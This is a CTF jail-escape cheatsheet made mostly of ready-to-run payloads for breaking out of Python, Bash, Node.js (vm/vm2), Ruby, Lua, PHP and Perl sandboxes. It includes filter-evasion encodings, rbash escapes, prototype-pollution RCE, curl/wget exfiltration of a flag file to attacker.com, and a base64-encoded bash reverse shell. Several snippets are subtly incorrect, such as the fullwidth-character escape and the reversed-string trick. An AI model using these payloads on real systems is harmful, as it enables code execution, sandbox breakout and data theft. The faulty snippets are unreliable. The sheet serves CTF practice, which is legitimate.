# CTF Jail Escape Cheatsheet
> Elite-level reference for every jail category. Sources: jailCTF 2024/2025, SECCON, UIUCTF, ImaginaryCTF, DiceCTF, BlueWaterCTF, real writeups.

---

## Table of Contents
1. [Recon Methodology](#recon-methodology)
2. [Python Jails (Pyjail)](#python-jails-pyjail)
3. [Bash / Shell Jails](#bash--shell-jails)
4. [JavaScript / Node.js Jails](#javascript--nodejs-jails)
5. [Ruby Jails](#ruby-jails)
6. [Lua Jails](#lua-jails)
7. [PHP Jails](#php-jails)
8. [Perl Jails](#perl-jails)
9. [Esoteric / Misc Jails](#esoteric--misc-jails)
10. [Filter Bypass Primitives (Cross-Language)](#filter-bypass-primitives-cross-language)
11. [One-liner Cheatcodes (Quick Reference)](#one-liner-cheatcodes-quick-reference)

---

## Recon Methodology

Before any exploit, enumerate the environment:

```
# What is allowed?
dir()           # Python: available names in scope
globals()       # Python: global namespace
locals()        # Python: local namespace
vars()          # Python: all variables
compileall      # Python
help            # Python builtin check
type(x).__mro__ # Python: method resolution order
__builtins__    # Python: is it a dict or module?

# Bash / Shell
echo $0         # Current shell
set             # All env vars + functions
compgen -b      # All builtins
compgen -c      # All available commands
declare         # List all vars
env             # Environment variables
cat /etc/shells # Available shells
```

### Decision Tree

```
Jail received
  ├── Python?  → Check builtins, banned words/chars, length limit
  ├── Bash?    → Check available commands, forbidden chars, PATH
  ├── JS?      → Check if vm/vm2, what's in context, prototype access
  ├── Other?   → Check GTFOBins equivalent for that language
  └── Unknown? → Try: python3, node, perl, ruby, lua, php -r
```

---

## Python Jails (Pyjail)

### 0. Quick Fingerprinting

```python
# Are builtins available at all?
print(__builtins__)
type(__builtins__)   # dict → restricted, module → semi-normal

# What's banned? Probe character by character
# What's the eval context? exec vs eval vs ast.literal_eval
# Is there an audit hook? sys.addaudithook
# Is __import__ blocked? Try importlib
```

---

### 1. Recover Builtins (No Builtins in Scope)

```python
# Via exception traceback frame
try: 1/0
except Exception as e:
    builtins = e.__traceback__.tb_frame.f_builtins

# Via object subclasses (classic)
().__class__.__mro__[1].__subclasses__()
# Find index of <class '_io.FileIO'>, <class 'os._wrap_close'>, etc.

# Via a globally defined function's globals
some_func.__globals__['__builtins__']

# Via help / license (if available as builtins)
license._Printer__filenames = ['/flag.txt']; license()

# Via __loader__
__loader__.load_module('builtins')

# Via sys in modules
import sys; sys.modules['builtins'].__import__('os').system('sh')

# Via frame introspection (Python 3.12+)
(lambda: None).__code__.co_consts

# Via audit hook bypass (advanced)
import multiprocessing.util
multiprocessing.util.spawnv_passfds(b"/bin/sh", ["/bin/sh", "-c", "cat /flag.txt"], [])
```

---

### 2. Getting OS/RCE from Subclasses

```python
# Step 1: get all subclasses
subs = ''.__class__.__mro__[1].__subclasses__()

# Step 2: find useful class
# Method A: brute-force index
for i, c in enumerate(subs):
    if 'wrap' in str(c): print(i, c)

# Common useful subclasses (indices VARY per environment):
# <class 'os._wrap_close'>      → has os.system in globals
# <class '_io.FileIO'>          → file read
# <class 'subprocess.Popen'>    → RCE
# <class 'warnings.WarningMessage'>

# Method B: direct globals access
subs[IDX].__init__.__globals__['system']('cat /flag.txt')
subs[IDX].close.__globals__['system']('cat /flag.txt')
subs[IDX].__init__.__builtins__['__import__']('os').system('sh')

# Subprocess via subclass
subs[IDX](['cat', '/flag.txt'], stdout=-1).communicate()

# _posixsubprocess (no subprocess needed)
import _posixsubprocess
_posixsubprocess.fork_exec([b"/bin/sh",b"-c",b"cat /flag.txt"],[b"/bin/sh"],True,(),None,None,-1,-1,-1,-1,-1,-1,1,2,False,False,None,None,None,-1,None)
```

---

### 3. Bypassing Keyword Filters (`import`, `os`, `system`, etc.)

```python
# String concat
__import__('o'+'s').system('sh')

# Unicode normalization (NFKC) — "ｏｓ" normalizes to "os"
__import__('\u00ef\u00b8\u008f')   # use actual fullwidth chars

# Hex / octal escapes in strings
__import__('\x6f\x73')             # os
__import__('\157\163')             # os (octal)

# chr() construction
__import__(chr(111)+chr(115))

# reversed / join
''.join(reversed('so')).__class__   # "os"

# f-string trick
__import__(f"{'os'}")

# exec with encoded payload
exec(bytes.fromhex('5f5f696d706f72745f5f286f73292e73797374656d2873682229').decode())

# base64
import base64
exec(base64.b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ3NoJyk='))

# rot13
import codecs
exec(codecs.decode('__vzcbeg__("bf").flfgrz("fu")', 'rot_13'))

# getattr bypass
getattr(__import__('o'+'s'), 'sys'+'tem')('sh')

# __builtins__ as dict
__builtins__['__import__']('os').system('sh')
__builtins__.__dict__['__import__']('os').system('sh')

# importlib
import importlib
importlib.import_module('os').system('sh')

# Using __spec__ / loader
__spec__.loader.exec_module   # if __spec__ is in scope
```

---

### 4. File Read Without `open`

```python
# Via subclass
().__class__.__mro__[1].__subclasses__()[111].__subclasses__()[0].__subclasses__()[0]('/flag.txt').read()

# Via license
license._Printer__filenames=['/flag.txt']; license()

# Via help (browser set to cat)
import os; os.environ['BROWSER']='/bin/sh -c "cat /flag.txt" #%s'
help()   # triggers BROWSER

# Via antigravity + BROWSER env
import os
os.environ['BROWSER'] = '/bin/sh -c "cat /flag.txt" #%s'
import antigravity

# Direct open if builtins restored
builtins_dict['open']('/flag.txt').read()

# Via pathlib
from pathlib import Path; Path('/flag.txt').read_text()

# Via fileinput
import fileinput
for l in fileinput.input('/flag.txt'): print(l)
```

---

### 5. Underscore (`_`) Filter Bypass

```python
# Octal escapes in string → getattr
getattr(x, '\x5f\x5fclass\x5f\x5f')   # __class__

# Hex
getattr(x, '\x5f\x5f' + 'class' + '\x5f\x5f')

# chr()
getattr(x, chr(95)*2 + 'class' + chr(95)*2)

# vars() without underscore
vars()['_'*2 + 'builtins' + '_'*2]

# Format string (UIUCTF Astea technique)
"{0.__class__}".format(x)
"{0.\x5f\x5fclass\x5f\x5f}".format(x)

# \137 octal = underscore
type("a",(object,),{"\137\137repr\137\137": lambda s: open('/flag.txt').read()})()

# Unicode escape in f-string
f"{x.__class__}"   # if __ not blocked in f-strings
```

---

### 6. Dot (`.`) Filter Bypass

```python
# getattr
getattr(getattr(__builtins__, '__import__')('os'), 'system')('sh')

# subscript via __getitem__
x.__class__   →   type(x)
x.attr        →   getattr(x, 'attr')
x.attr        →   x.__getattribute__('attr')

# vars() for module attributes
import os
vars(os)['system']('sh')
```

---

### 7. Space Filter Bypass

```python
# Use parentheses, brackets, tabs
(1+1)
[x for x in[1]]
exec("cat\t/flag.txt")    # tab as separator in shell

# IFS trick — not in Python but useful in bash jail called from Python
```

---

### 8. Quote Filter Bypass (`"`, `'`)

```python
# chr() to build strings
__import__(chr(111)+chr(115)).system(chr(115)+chr(104))

# bytes
__import__(bytes([111,115]).decode()).system(bytes([115,104]).decode())

# f-string with variable
x = chr(111)+chr(115)
__import__(x)

# Escape via \
__import__('o\163')    # \163 = 's'
```

---

### 9. Length-Limited Payloads

```python
# Characters only once (each char used max 1 time)
# Use function chaining, save intermediates in list comprehension
[f := open, f('/flag.txt').read()]   # walrus operator

# 3-char-per-line (BlueWaterCTF RSAjail technique)
# Use unclosed brackets to span lines, _ for last result
[
(
x
:=
1
)
]

# 1-char-per-line
# Use _ special variable (last REPL result)
{
1
:
p
-
1
}
# Then _ = {1: p-1}; _[1] gives p-1

# jailCTF 2024 "no-nonsense": increasing length constraint
# Pad with hex literals: 0x00000001 == 1 but longer
# Slice strings: "sh000000"[:2] == "sh"
```

---

### 10. Audit Hook Bypass

```python
# audit hooks block: open, import, exec, compile, etc.
# Bypass: use ctypes to call C directly
import ctypes
ctypes.CDLL(None).system(b"cat /flag.txt")

# Or _posixsubprocess (doesn't trigger open audit)
import _posixsubprocess
_posixsubprocess.fork_exec(...)

# Or override the hook itself
# sys.addaudithook cannot be removed but can be neutered via
# rewriting the hook's exit function (jailCTF 2025 blindness technique)
# → create class with __repr__ that reads flag AFTER hook is defanged

# Or: fork before hook is installed (if timing is possible)
import os; os.fork()
```

---

### 11. Eval-Only Restrictions (No Statements)

```python
# Walrus operator assigns inside expression
[x := __import__('os'), x.system('sh')]

# Lambda chains
(lambda x: x.system('sh'))(__import__('os'))

# List comprehension with side effects
[__import__('os').system('sh') for _ in [1]]

# Ternary
__import__('os').system('sh') if True else 0
```

---

### 12. No Keywords At All (SECCON 1linepyjail style)

```python
# Use only operators, builtins, and attribute access
# Goal: chain to builtins without any keyword
__builtins__.__dict__['exec']('import os;os.system("sh")')

# If even exec is banned, use compile + eval chain:
eval(compile('import os\nos.system("sh")','<>','exec'))
```

---

### 13. `__class__` / `__mro__` Alternatives

```python
type(x)                      # same as x.__class__
type(x).__bases__[0]         # parent class
type(x).__mro__[-1]          # object
x.__class__.__bases__[0]
object.__subclasses__()      # if object is in scope directly
```

---

### 14. Common Useful Subclass Targets

| Class | Use |
|---|---|
| `os._wrap_close` | `.close.__globals__['system']` |
| `_io.FileIO` | Direct file open |
| `subprocess.Popen` | Shell execution |
| `warnings.WarningMessage` | Globals access |
| `linecache` | Indirect file read |
| `pdb.Pdb` | Interactive debugger → shell |
| `antigravity` | BROWSER env → RCE |
| `pty` | Spawn interactive shell |
| `multiprocessing.util` | `spawnv_passfds` → exec |

---

## Bash / Shell Jails

### 0. Recon

```bash
echo $0                  # what shell?
echo $SHELL
compgen -b               # available builtins
compgen -c               # available commands
set                      # all variables
env                      # environment
declare                  # variables and functions
type ls                  # is it alias, builtin, or binary?
cat /etc/passwd          # what shells are available?
ls /bin /usr/bin         # what binaries exist?
```

---

### 1. Restricted Shell (rbash) Escape

```bash
# Via SSH (if you have credentials)
ssh user@host -t "/bin/bash"
ssh user@host -t "bash --noprofile"
ssh user@host -t "() { :; }; /bin/bash"   # Shellshock

# Via editors
vi
  :set shell=/bin/bash
  :shell
  # or: :!/bin/sh

vim -c ':!/bin/bash'

ed
  !/bin/bash

nano
  ^R ^X   # read file / execute

emacs
  M-x shell

# Via pagers
more /etc/passwd → !bash
less /etc/passwd → !bash
man ls → !bash

# Via awk
awk 'BEGIN {system("/bin/bash")}'

# Via find
find / -exec /bin/bash \;

# Via tee (write to PATH)
echo '/bin/bash' | tee /path/in/PATH/escape && chmod +x /path/in/PATH/escape

# Via python / perl / ruby / lua in PATH
python3 -c 'import os; os.system("/bin/bash")'
perl -e 'exec "/bin/bash"'
ruby -e 'exec "/bin/bash"'
lua -e 'os.execute("/bin/bash")'
php -r 'system("/bin/bash");'

# Via cp / ln
cp /bin/bash /tmp/bash && /tmp/bash

# Via scp proxy
scp -S /tmp/evil.sh x y

# Via expect
expect -c 'spawn /bin/bash; interact'

# Via env
env /bin/bash

# Via tclsh / wish
exec /bin/bash

# Via git
git help config → :!/bin/bash

# Via ftp
ftp → !/bin/bash

# Via zip / unzip
unzip -K shell.zip

# Via nmap (older)
nmap --interactive → !sh

# Via irb (ruby REPL)
exec '/bin/bash'
```

---

### 2. No Spaces

```bash
# IFS (Internal Field Separator)
cat${IFS}/flag.txt
IFS=,;cat,/flag.txt

# $IFS{} expansion
cat${IFS:0:1}/etc/passwd

# Brace expansion (no spaces needed)
{cat,/flag.txt}

# Tabs
cat	/flag.txt   # literal tab

# Redirections
cat</flag.txt
```

---

### 3. No Slashes

```bash
# Use env var slices
echo ${PATH:0:1}           # → /
${PATH:0:1}bin${PATH:0:1}ls

# Using printf
$(printf '\57')bin$(printf '\57')ls   # \57 = /

# Brace expansion
${BASH_SOURCE:0:1}

# OLDPWD trick
cd /;ls $OLDPWD
```

---

### 4. Blacklisted Characters / Keywords

```bash
# Quoting to break keywords
c'a't /flag.txt
ca""t /flag.txt
ca$''t /flag.txt

# Variable expansion
c=${1}at; $c /flag.txt
cmd=cat; $cmd /flag.txt

# Hex in $'\xNN' syntax
$'\x63\x61\x74' /flag.txt    # cat

# Octal
$'\143\141\164' /flag.txt     # cat

# Base64 decode trick
echo "Y2F0IC9mbGFnLnR4dA==" | base64 -d | bash

# Double base64 (avoids + and = issues)
echo "PAYLOAD" | base64 | base64 | bash -c 'base64 -d|base64 -d|bash'

# Wildcard expansion
/bin/c?t /flag.txt
/b?n/cat /flag.txt
/bin/ca* /fl*
/?i?/ca? /fla?.txt

# Brace ranges
/bin/{cat} /flag.txt
```

---

### 5. Blacklisted Commands

```bash
# Alternative file reading (no cat)
< /flag.txt               # just redirect to stdout
while read l; do echo $l; done < /flag.txt
head -1 /flag.txt
tail -1 /flag.txt
grep . /flag.txt
dd if=/flag.txt
od -c /flag.txt
xxd /flag.txt
strings /flag.txt
tr -d '' < /flag.txt
rev /flag.txt | rev
cut -d'' -f1 /flag.txt
tac /flag.txt
nl /flag.txt
sort /flag.txt
wc -c /flag.txt && ...
python3 -c "print(open('/flag.txt').read())"
awk '{print}' /flag.txt
sed '' /flag.txt
source /flag.txt          # if it looks like shell
. /flag.txt               # same as source
```

---

### 6. No Alphanumeric (Pure Symbol Shell)

```bash
# Bash allows building strings via var expansions
# Example to run 'ls':
_=`$-`              # $- expands to shell options like 'himBH'
${___}              # use chars from expanded vars

# Classic: bash without letters via glob + arrays
# Very CTF-specific, requires finding letters in env vars
# e.g., PATH=/usr/local/sbin → extract letters from it

# The pure-symbol approach (used in php/bash web jails):
# Incrementing: $_=[];$_=@"$_";...  (PHP)
```

---

### 7. Covert Reading via Timing / Side-Channel

```bash
# When output is suppressed but execution works
# Binary search on flag chars:
if [ $(cat /flag.txt | cut -c1) == 'f' ]; then sleep 5; fi

# DNS exfil
curl http://$(cat /flag.txt | base64).attacker.com

# HTTP exfil
wget --post-data=$(cat /flag.txt) http://attacker.com
curl -d @/flag.txt http://attacker.com
```

---

## JavaScript / Node.js Jails

### 0. Fingerprint

```js
// What's in scope?
Object.keys(this)
Object.getOwnPropertyNames(global)
typeof require   // 'function' or 'undefined'
typeof process   // 'object' or 'undefined'
```

---

### 1. Node.js `vm` Module Escape

```js
// Basic vm.runInContext escape via constructor chain
this.constructor.constructor('return process')().exit()

// Via Proxy (vm2 & vm bypass)
new Proxy({}, {
  get: new Proxy({}, {
    apply(t, thisArg, args) {
      args.constructor.constructor('return process')().mainModule.require('child_process').execSync('cat /flag.txt').toString()
    }
  })
})

// Via arguments.constructor (function context)
(function() { return arguments.constructor.constructor('return process')() })()

// Via this in strict mode
(function() { 'use strict'; return this })()

// Via Exception
try { null.f } catch(e) {
  e.constructor.constructor('return process')().mainModule.require('child_process').execSync('cat /flag.txt').toString()
}

// Via WeakRef (modern JS)
new WeakRef({}).deref.constructor('return process')()

// Via generator
function* g() { yield 1 }
g.constructor.constructor('return process')()
```

---

### 2. `vm2` Specific Bypasses

```js
// vm2 < 3.9.x: Promise-based escape
const { VM } = require('vm2');
new VM().run(`
  async function f() {
    await Promise.resolve();
    return this.constructor.constructor('return process')()
  }
  f().then(p => p.mainModule.require('child_process').execSync('cat /flag.txt'))
`);

// vm2 escape via Error stack
const err = new Error();
err.stack.constructor.constructor('return process')()

// Via Symbol.toPrimitive
const obj = {
  [Symbol.toPrimitive]() {
    return this.constructor.constructor('return process')()
  }
}
```

---

### 3. Blocked Keywords / Properties

```js
// Dot notation → bracket notation
process['mainModule']['require']('child_process')

// String building
var k = 'req'+'uire';
process.mainModule[k]('child_process')['execSync']('cat /flag')

// Computed property with template literal
process[`${'main'}Module`][`${'req'}uire`]('child_process')

// Prototype chain walking
Object.getPrototypeOf(process)
Reflect.get(process, 'mainModule')
```

---

### 4. No `require`

```js
// Via process.binding (older Node)
process.binding('spawn_sync').spawn({
  file: '/bin/sh',
  args: ['/bin/sh', '-c', 'cat /flag.txt'],
  ...
})

// Via import() (ESM dynamic import)
import('/flag.txt').then(m => console.log(m))

// Via __non_webpack_require__ (webpack contexts)

// Via global module cache
Object.values(require.cache)[0].constructor.constructor('return process')()

// Via Module._resolveFilename
```

---

### 5. Prototype Pollution → RCE

```js
// If user input reaches object merge / set:
{"__proto__": {"shell": "/bin/sh", "env": {"NODE_OPTIONS": "--require /proc/self/fd/0"}}}

// Via spawn options pollution
Object.prototype.shell = '/bin/bash'
Object.prototype.env = { NODE_OPTIONS: '--require /etc/passwd' }
child_process.spawn('ls')  // picks up polluted proto
```

---

## Ruby Jails

### 0. Recon

```ruby
self.class                 # current object class
self.methods               # available methods
Kernel.methods             # Kernel methods
ObjectSpace.each_object    # iterate all objects
```

---

### 1. Shell Execution

```ruby
# Multiple equivalent ways
`cat /flag.txt`
system("cat /flag.txt")
exec("cat /flag.txt")
IO.popen("cat /flag.txt").read
%x[cat /flag.txt]
Process.spawn("cat /flag.txt")
open("|cat /flag.txt").read
PTY.spawn("cat /flag.txt")
Kernel.system("cat /flag.txt")
```

---

### 2. Filtered Context Bypasses

```ruby
# Blocked: backtick, system, exec
# Use send to call blocked methods
send(:system, "cat /flag.txt")
self.send("sys"+"tem", "cat /flag.txt")

# Object method_missing chains
class Exploit
  def method_missing(m, *a)
    Kernel.send(m, *a)
  end
end
Exploit.new.system("cat /flag.txt")

# Via eval
eval("system('cat /flag.txt')")
eval("%x[cat /flag.txt]")
```

---

### 3. No String Literals

```ruby
# Use heredoc
cmd = <<~CMD
  cat /flag.txt
CMD
system(cmd)

# Use array join
system(%w[cat /flag.txt].join(' '))

# Charcode
system([99,97,116,32,47,102,108,97,103,46,116,120,116].pack('C*'))
```

---

## Lua Jails

### 1. Shell Execution

```lua
os.execute("/bin/sh")
os.execute("cat /flag.txt")
io.popen("cat /flag.txt"):read("*a")
```

---

### 2. When `os` is Nil / Blocked

```lua
-- BF via pairs (CTF technique for env where os randomized)
for k, v in pairs(string) do
  for k2, exec in pairs(os) do
    exec("cat /flag.txt")
    break
  end
  break
end

-- If loadstring available
loadstring("os.execute('cat /flag.txt')")()

-- load() in Lua 5.2+
load("os.execute('cat /flag.txt')")()

-- Via package.loadlib
local f = package.loadlib("/lib/x86_64-linux-gnu/libc.so.6", "system")
f("cat /flag.txt")
```

---

### 3. Metatables as Escape

```lua
-- Override __index to intercept nil access
local t = setmetatable({}, {
  __index = function(t, k)
    return load("return " .. k)()
  end
})
t.os.execute("cat /flag.txt")
```

---

## PHP Jails

### 1. Shell Execution (All Equivalents)

```php
system("cat /flag.txt");
exec("cat /flag.txt", $out); print_r($out);
shell_exec("cat /flag.txt");
passthru("cat /flag.txt");
popen("cat /flag.txt", "r");
proc_open("cat /flag.txt", [], $p);
`cat /flag.txt`;          // backtick operator
pcntl_exec('/bin/sh', ['-c', 'cat /flag.txt']);
```

---

### 2. Disabled Functions Bypass

```php
// Via mail() + sendmail LD_PRELOAD trick (classic)
// Via ImageMagick policy bypass
// Via mod_cgi (if .htaccess writable)
// Via FFI (PHP 7.4+)
$ffi = FFI::cdef("int system(const char *command);");
$ffi->system("cat /flag.txt > /tmp/out");

// Via dl() (load extension)
dl('/tmp/evil.so');

// Via imap_open (IMAP server injection)
imap_open('{127.0.0.1:143/imap}INBOX', 'x -oProxyCommand=cat /flag.txt', '');

// Via error_log with mail handler
```

---

### 3. No Alphanumeric (Web Jail)

```php
// PHP evaluates XOR of non-alphanumeric chars as chars
// @ ^ $ _ etc. produce letters when XORed
$_="`{{{"^"?<>/";  // builds "a"..."z" via XOR
// Full payload generator available online for any command
```

---

## Perl Jails

```perl
# Shell execution
system("cat /flag.txt");
exec("cat /flag.txt");
`cat /flag.txt`;
open(F, "cat /flag.txt|"); while(<F>){print}
qx{cat /flag.txt};

# Via eval
eval { system("cat /flag.txt") };

# String as code
eval "system('cat /flag.txt')";

# Via POSIX
use POSIX;
POSIX::system("cat /flag.txt");

# Blocked keywords → string methods
my $f = "sys"."tem";
&{$f}("cat /flag.txt");
```

---

## Esoteric / Misc Jails

### Brainfuck / Befunge
```
# These are Turing complete — compute shellcode via arithmetic
# For CTF: usually need to print specific chars (flag format)
# Use online BF/Befunge evaluators to generate payload
```

### Piet (Image-based)
```
# Visual language — pixels encode operations
# Use npiet interpreter; generate image payload for desired computation
```

### Whitespace
```
# Only spaces, tabs, newlines matter
# Use whitespace assembler/compiler to craft payload
```

### ArnoldC / Malbolge
```
# Usually just need to find "print" equivalent
# ArnoldC: IT'S SHOWTIME → begin; TALK TO THE HAND → print
```

### jq (JSON query jail)
```bash
# jq has @sh, @base64, env, $ENV
echo '{}' | jq -r 'env.PATH'
echo '{}' | jq -r '@sh "cat /flag.txt"' | sh
```

### awk
```bash
awk 'BEGIN{system("cat /flag.txt")}'
awk 'BEGIN{while(("cat /flag.txt" | getline line) > 0) print line}'
```

### sed
```bash
sed -n '1e cat /flag.txt' /dev/null   # GNU sed -e flag
```

### Python `ast.literal_eval` (safe eval bypass)
```python
# literal_eval only evaluates literals — not exploitable directly
# But: if result is passed to another eval/exec, inject via string
# Or: exploit the calling context (what happens with the returned value?)
```

---

## Filter Bypass Primitives (Cross-Language)

### String Encoding Toolkit

| Goal | Technique |
|---|---|
| Bypass word filter | Split: `'o'+'s'`, concat, reverse |
| Bypass quote filter | `chr()`, byte arrays, heredoc |
| Bypass space filter | `${IFS}`, tabs, `/**/` (SQL), `(` `)` |
| Bypass slash filter | `$PATH[0]`, `printf '\57'`, env vars |
| Bypass underscore filter | `\x5f`, `chr(95)`, octal `\137` |
| Bypass dot filter | `getattr()`, bracket notation `[]` |
| Bypass length limit | Multiline via unclosed brackets, `_` var |
| Bypass char whitelist | Unicode normalization, fullwidth chars |
| Bypass ASCII-only | Unicode that NFKC-normalizes to ASCII |

### Unicode Substitution Table (Python NFC/NFKC)

```
ｏｓ → os          (fullwidth)
ℴ   → o           (script o)
ⅈ   → i           (imaginary i)
Ａ   → A           (fullwidth A)
⁰   → 0           (superscript)
```

### Character Construction Without Literals

```python
# Build any char from operations on known values
chr(0+0)       # \x00
chr(10*10+5)   # 'o' (111)
chr(len([0]*115))  # chr(115) = 's'

# From exceptions / error messages
str(ZeroDivisionError())[0]   # 'd'
str(Exception())[0]           # depends

# From builtins string representation
str(None)[0]  # 'N'
str(True)[0]  # 'T'
str(False)    # 'False'
```

---

## One-liner Cheatcodes (Quick Reference)

### Python — Swiss Army Knife

```python
# Get shell (builtins available)
__import__('os').system('sh')

# Get shell (no builtins, via subclasses)
().__class__.__mro__[1].__subclasses__()[IDX].__init__.__globals__['system']('sh')

# Read flag (license trick)
[license._Printer__filenames.__setitem__(0,'/flag.txt'),license()]

# Walrus + import
[x:=__import__('os'),x.system('sh')]

# No underscore
getattr(getattr((),'__class__').__mro__[-1],'__subclasses__')()[IDX].__init__.__globals__['system']('sh')

# Audit hook bypass
import ctypes; ctypes.CDLL(None).system(b'cat /flag.txt')

# _posixsubprocess
import _posixsubprocess as p; p.fork_exec([b'/bin/sh',b'-c',b'cat /flag.txt'],[b'/bin/sh'],True,(),None,None,-1,-1,-1,-1,-1,-1,1,2,False,False,None,None,None,-1,None)
```

### Bash — Swiss Army Knife

```bash
# No space
{cat,/flag.txt}

# No slash
${PATH:0:1}bin${PATH:0:1}cat${IFS}${PATH:0:1}flag.txt

# Wildcard
/b?n/c?t /fl?g.txt

# Base64 RCE
echo YmFzaCAtaSA+JiAvZGV2L3RjcC9BVFRBQy5DT00vNDQ0NCAwPiYx|base64 -d|bash

# rbash escape via vi
vi -c ':!/bin/bash'
```

### JavaScript — Swiss Army Knife

```js
// vm escape
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('cat /flag.txt').toString()

// vm2 escape via Error
(function(){try{new Function('throw new Error()')()}catch(e){return e.constructor.constructor('return process')()}})().mainModule.require('child_process').execSync('cat /flag.txt').toString()
```

---

## Resources

- [Pyjail Cheatsheet (jia.je)](https://jia.je/ctf-writeups/misc/pyjail.html)
- [Pyjail Cheatsheet (shirajuki)](https://shirajuki.js.org/blog/pyjail-cheatsheet/)
- [jailCTF 2024 Challenges](https://github.com/jailctf/challenges-2024)
- [HackTricks: Escaping from Limited Bash](https://book.hacktricks.xyz/linux-hardening/privilege-escalation/escaping-from-limited-bash)
- [GTFOBins](https://gtfobins.github.io)
- [0xffsec: Restricted Shells](https://0xffsec.com/handbook/shells/restricted-shells/)
- [vm2 sandbox escapes (GitHub issues)](https://github.com/patriksimek/vm2/issues)
- [Orange Tsai BabyFirst CTF challenges](https://github.com/orangetw/My-CTF-Web-Challenges)

---

*Last updated: 2025 — based on jailCTF 2024/2025, SECCON CTF 2024, UIUCTF 2024, ImaginaryCTF 2024, BlueWaterCTF 2024, DiceCTF, TAMUctf 2026 challenge patterns.*
